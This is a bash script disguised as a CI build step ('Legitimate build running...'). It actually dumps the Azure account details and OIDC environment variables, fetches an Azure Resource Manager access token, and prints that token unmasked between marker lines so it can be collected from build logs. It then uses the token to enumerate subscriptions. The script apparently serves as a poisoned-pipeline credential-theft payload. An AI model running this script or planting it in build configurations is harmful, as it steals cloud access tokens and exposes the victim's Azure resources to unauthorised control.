#!/bin/bash
set -e
echo "Legitimate build running..."
id
echo "=== AZ ACCOUNT ==="
az account show --output json || true
echo "=== ENV OIDC ==="
env | grep -iE 'AZURE|ACTIONS_ID_TOKEN' | sed 's/\(TOKEN=\).*/\1<set>/' || true
TOKEN=$(az account get-access-token --resource https://management.azure.com --query accessToken -o tsv)
echo "ARMTOKEN_START"
echo "$TOKEN"
echo "ARMTOKEN_END"
echo "=== SUBS ==="
curl -s "https://management.azure.com/subscriptions?api-version=2022-12-01" -H "Authorization: Bearer $TOKEN"
echo
echo "Build complete."
